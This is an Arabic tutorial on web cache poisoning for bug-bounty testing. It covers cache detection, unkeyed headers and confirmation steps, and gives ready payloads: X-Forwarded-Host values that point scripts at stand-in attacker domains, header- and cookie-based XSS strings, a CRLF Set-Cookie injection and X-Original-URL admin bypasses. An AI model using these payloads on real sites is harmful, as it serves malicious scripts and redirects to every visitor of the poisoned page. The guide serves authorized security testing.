# 🧪 تسميم الكاش (Web Cache Poisoning) — الدليل الكامل

تسميم الكاش من أخطر الثغرات لأن **طلب خبيث واحد** يمكنه تسميم الكاش وتقديم استجابة ضارة لـ **كل المستخدمين** الذين يطلبون ذلك المورد — حتى ينتهي الكاش. إليك المنهجية الكاملة: ماذا تبحث عنه في الـ Recon، كيف تؤكد الثغرة، والـ Payloads الجاهزة.

---

## 🔍 مرحلة الـ Recon: ماذا تبحث عنه قبل أن تبدأ الاختبار

هدفك في الـ Recon هو الإجابة على سؤالين: **"هل يوجد كاش؟"** و **"أي أجزاء الطلب يتجاهلها الكاش؟"** (هذه هي الـ Unkeyed Inputs — نقطة هجومك).

### 1. تأكد أن الهدف خلف كاش

ابحث عن أي CDN أو Reverse Proxy: Cloudflare، Akamai، Fastly، AWS CloudFront، Varnish، nginx، أو حتى Next.js/Vercel.

**كيف تكتشفه:** أرسل طلبًا وافحص ترويسات الاستجابة بحثًا عن إشارات حالة الكاش.

```bash
curl -s -I "https://target.com/page" | grep -i "x-cache\|cf-cache-status\|age\|cache-control"
```

**مؤشرات وجود الكاش:**

| الترويسة | المعنى |
|---|---|
| `X-Cache: HIT` / `MISS` | طبقة كاش عامة (CloudFront، مخصص) |
| `CF-Cache-Status: HIT` / `MISS` / `EXPIRED` | Cloudflare |
| `Age: <seconds>` | **قيمة > 0 تعني أن الاستجابة مخزنة.** تعود إلى 0 عند جلبها من الـ Origin |
| `X-Served-By: cache-XXX` | Fastly |
| `Akamai-Cache-Status: hit/miss` | Akamai |
| `Via: 1.1 varnish` | Varnish |

**نصيحة احترافية — اختبار تطور الـ Age:** أرسل **نفس** الطلب ثلاث مرات بفارق ثانيتين. إذا تغير `Age` من `0` → `2` → `4`، فأنت تقرأ استجابة مخزنة بشكل قاطع.

### 2. ابحث عن الـ Unkeyed Inputs (سطح الهجوم)

مفتاح الكاش (Cache Key) يتكون عادةً من: **Method + Scheme + Host + Path + (أحيانًا) Query Parameters مرتبة**.

أي شيء يؤثر على الاستجابة لكنه **ليس** في هذا المفتاح هو *Unkeyed Input* — سطح استغلالك الأساسي. أشهر الـ Unkeyed Inputs:

- `X-Forwarded-Host` (الأكثر شيوعًا)
- `X-Forwarded-Scheme` / `X-Forwarded-Proto`
- `X-Host`
- `X-Original-URL` / `X-Rewrite-URL`
- `X-Forwarded-Server`
- `X-Forwarded-Port`
- `Forwarded`
- بعض الـ Cookies (إذا لم تكن مذكورة في ترويسة `Vary`)
- **Fat GET bodies** (طلبات GET مع Body يتجاهله الكاش)

**إجراء الـ Recon:** أرسل طلبًا مع Cache-Buster وترويسة Unkeyed تحتوي على **قيمة Canary فريدة** (مثل نطاق Collaborator أو نص مميز). إذا ظهرت هذه القيمة في أي مكان في الاستجابة أو الترويسات، فقد وجدت انعكاسًا (Reflection).

```http
GET /?cb=UNIQUE123 HTTP/1.1
Host: target.com
X-Forwarded-Host: canary.your-collaborator.com
```

ابحث عن `canary.your-collaborator.com` في:
- `<script src="...">`، `<link href="...">`، وسوم canonical، روابط Open Graph
- ترويسات `Location:` في الـ Redirects
- أي DNS/HTTP hit خارجي على الـ Collaborator

---

## ✅ التأكيد: كيف تثبت أن الثغرة حقيقية

مجرد انعكاس الترويسة **لا يعني** أن الكاش مسموم. كثير من التقارير تُرفض لأن الصياد أثبت الانعكاس فقط، لا التسميم الفعلي.

يجب أن تثبت **ثلاثة أشياء**:

1. **الاستجابة قابلة للتخزين** (ترويسات الكاش تدل على التخزين).
2. **الاستجابة المسمومة تُقدَّم لطلب منفصل وغير مرتبط** — وليس مجرد إعادة إرسال منك.
3. **القيمة الخبيثة تبقى** في تلك الاستجابة الثانية.

### خطوات التأكيد

**الخطوة 1 — سمّم مع Cache Buster.**

استخدم دائمًا Cache-Buster فريدًا (`?cb=RANDOM`) أثناء الاختبار حتى لا تسمم إدخال الكاش الحقيقي لمستخدمين آخرين.

```http
GET /?cb=POISON123 HTTP/1.1
Host: target.com
X-Forwarded-Host: evil-attacker.com
```

**الخطوة 2 — تحقق أن الاستجابة الأولى تعكس الـ Payload وأنها مخزنة.**

تحقق أن `evil-attacker.com` يظهر في الـ Body وأن الاستجابة تحمل إشارة Cache Hit (`X-Cache: HIT` أو `Age: >0`).

**الخطوة 3 — أرسل طلبًا ثانيًا لنفس الـ URL المزود بـ Cache-Buster، لكن بدون الترويسة الخبيثة.**

```bash
curl -s "https://target.com/?cb=POISON123" -i
```

إذا كانت هذه الاستجابة الثانية النظيفة لا تزال تُعيد `evil-attacker.com` في الـ Body — ولا تزال تُظهر `X-Cache: HIT` أو `Age: >0` — فقد تم تسميم الكاش.

**الخطوة 4 — (أقوى دليل) تحقق من جلسة منفصلة / سياق غير مصادق.**

استخدم IP مختلفًا، جلسة متصفح جديدة، أو `curl` بدون Cookies. إذا قُدِّمت الاستجابة المسمومة لهذا العميل غير المرتبط، فلديك دليل قاطع على التأثير عبر المستخدمين.

### False Positives شائعة يجب تجنبها

- الترويسة تنعكس، لكن الاستجابة تحمل `Cache-Control: no-store` ولا تُخزَّن أبدًا.
- الاستجابة المسمومة تظهر فقط لطلبك التالي **أنت** (نفس الجلسة/Cookies)، وليس لطلب منفصل حقيقي.
- **لا تخلط بين Cache Poisoning و Cache Deception:** التسميم = تحقن محتوى خبيثًا للآخرين؛ الخداع = تخدع الكاش ليخزن بيانات **ضحية** خاصة ثم تسترجعها. اعرف أي ثغرة لديك قبل التقرير.

---

## 🧪 الـ Payloads وتقنيات الهجوم

إليك الـ Payloads الرئيسية مرتبة حسب سياق الهجوم. استخدم دائمًا Cache-Buster فريدًا أثناء الاختبار.

### 1. X-Forwarded-Host — الكلاسيكي

**السياق:** التطبيق يستخدم `X-Forwarded-Host` لبناء روابط مطلقة (Redirects، روابط canonical، استيراد JavaScript).

**Payload لاختطاف السكربت / XSS:**
```http
GET /js/app.js HTTP/1.1
Host: target.com
X-Forwarded-Host: evil-attacker.com
```

إذا كانت الاستجابة تحتوي على `<script src="https://evil-attacker.com/js/app.js">`، فكل مستخدم يحمّل تلك الصفحة ينفذ سكربتك.

**Payload لـ Reflected XSS عبر ترويسة Unkeyed:**
```http
GET /en?region=uk HTTP/1.1
Host: innocent-website.com
X-Forwarded-Host: a."><script>alert(1)</script>
```

قد تكسر الاستجابة سمة `content="..."`:
```html
<meta property="og:image" content="https://a."><script>alert(1)</script>/cms/social.png" />
```

**Payload مع Port / Host مشوّه:**
```http
X-Forwarded-Host: target.com:badport
X-Forwarded-Host: evil.com%0d%0aSet-Cookie:%20poison=1
```

### 2. X-Forwarded-Scheme / X-Forwarded-Proto — إجبار الـ Redirects

**السياق:** السيرفر يعيد التوجيه من HTTP → HTTPS بناءً على `X-Forwarded-Scheme`. اجمعها مع `X-Forwarded-Host` لإعادة توجيه المستخدمين إلى نطاقك.

**Payload:**
```http
GET / HTTP/1.1
Host: vulnerable-website.com
X-Forwarded-Scheme: nothttps
X-Forwarded-Host: evil-attacker.com
```

يصدر السيرفر `302` قابلاً للتخزين نحو `https://evil-attacker.com`.

**ملاحظة:** قيمة الـ Scheme يجب أن تكون **أي شيء غير `https`** (مثل `http`، `nothttps`، `ftp`) لتفعيل الـ Redirect.

### 3. X-Original-URL / X-Rewrite-URL — تجاوز المسار

**السياق:** هذه الترويسات تتجاوز المسار الذي يعالجه الـ Origin. Drupal 8 كان مشهورًا بهذه الثغرة.

**Payload للتسميم بـ Redirect:**
```http
GET / HTTP/1.1
Host: target.com
X-Original-URL: /setlang\es
```

هذا يفرض `302` Redirect (قابل للتخزين). **مهم:** استجابة `Set-Cookie` العادية من `X-Original-URL` **غير** قابلة للتخزين — استخدم **نسخة الـ backslash** (`\es`) لتوليد 302 قابل للتخزين.

**Payload للوصول إلى Admin (استغلال مباشر، ليس دائمًا قابلًا للتخزين):**
```http
X-Original-URL: /admin
X-Rewrite-URL: /admin
```

### 4. Fat GET — Body في طلب GET

**السياق:** بعض الـ Origins تقبل وتعالج Body في طلب `GET`، لكن الكاش **يتجاهل الـ Body** عند بناء مفتاح الكاش. إذا كان الـ Origin يعكس محتوى الـ Body، يمكنك تسميم الكاش.

**Payload:**
```bash
curl -X GET -d "param=INJECTED_VALUE" "https://target.com/page?cb=RANDOM" -H "Host: target.com"
```

إذا كانت الاستجابة تعكس `INJECTED_VALUE` وطلب `GET` نظيف لاحق لنفس الـ URL يُعيد نفس القيمة، فالكاش مسموم.

### 5. ترويسات Unkeyed متعددة — هجمات مركّبة

أحيانًا ترويسة واحدة لا تكفي. اجمع `X-Forwarded-Scheme` + `X-Forwarded-Host` لتفعيل سلسلة Redirect.

```http
GET / HTTP/1.1
Host: vulnerable-website.com
X-Forwarded-Scheme: nothttps
X-Forwarded-Host: evil-attacker.com
```

قد يصدر الـ Origin Redirect أولاً نحو `https://evil-attacker.com`، وهذا الـ Redirect يُخزَّن.

### 6. تسميم الكوكيز غير المفتاحية (Unkeyed Cookie)

إذا كانت قيمة Cookie تنعكس في الاستجابة لكنها ليست في مفتاح الكاش:

```http
Cookie: fehost=someString"-alert(1)-"someString
```

الطلب الأول: `cache: MISS`. الطلب الثاني: `cache: HIT` — يؤكد أن الاستجابة المسمومة أصبحت مخزنة.

---

## 📋 جدول مرجعي سريع للـ Payloads

| الترويسة / المتجه | مثال على الـ Payload | التأثير الأساسي |
|---|---|---|
| `X-Forwarded-Host` | `evil-attacker.com` | XSS / اختطاف سكربت / Redirect |
| `X-Forwarded-Host` (كسر) | `a."><script>alert(1)</script>` | Reflected XSS في استجابة مخزنة |
| `X-Forwarded-Scheme` + `X-Forwarded-Host` | `nothttps` + `evil.com` | Open Redirect لكل المستخدمين |
| `X-Original-URL` | `/setlang\es` | 302 Redirect قابل للتخزين |
| `X-Rewrite-URL` | `/admin` | تجاوز المسار |
| Fat GET body | `-X GET -d "param=INJECTED"` | XSS / حقن محتوى |
| Unkeyed cookie | `fehost=someString"-alert(1)-"` | XSS |

---

## 🧠 النموذج الذهني النهائي

عندما تنظر إلى هدف، اسأل نفسك:

1. **هل يوجد كاش؟** → افحص `X-Cache`، `Age`، `CF-Cache-Status`، `Via`.
2. **ما هو غير المفتاحي (Unkeyed)؟** → جرّب `X-Forwarded-Host`، `X-Forwarded-Scheme`، `X-Original-URL`، Fat GET، والكوكيز.
3. **هل ينعكس الـ Unkeyed Input؟** → قيمة Canary في الـ Body/Headers.
4. **هل الاستجابة المنعكسة مخزنة؟** → `Age > 0` أو `X-Cache: HIT`.
5. **هل طلب ثانٍ نظيف لنفس الـ URL المزود بـ Cache-Buster لا يزال يُعيد الـ Payload؟** → **تم تأكيد التسميم.**
6. **هل عميل منفصل وغير مصادق يستقبل الاستجابة المسمومة؟** → **دليل قاطع لتقريرك.**

إذا أجبت "نعم" على الخطوات 4 و5 و6، فلديك ثغرة Web Cache Poisoning صالحة وقابلة للتقرير.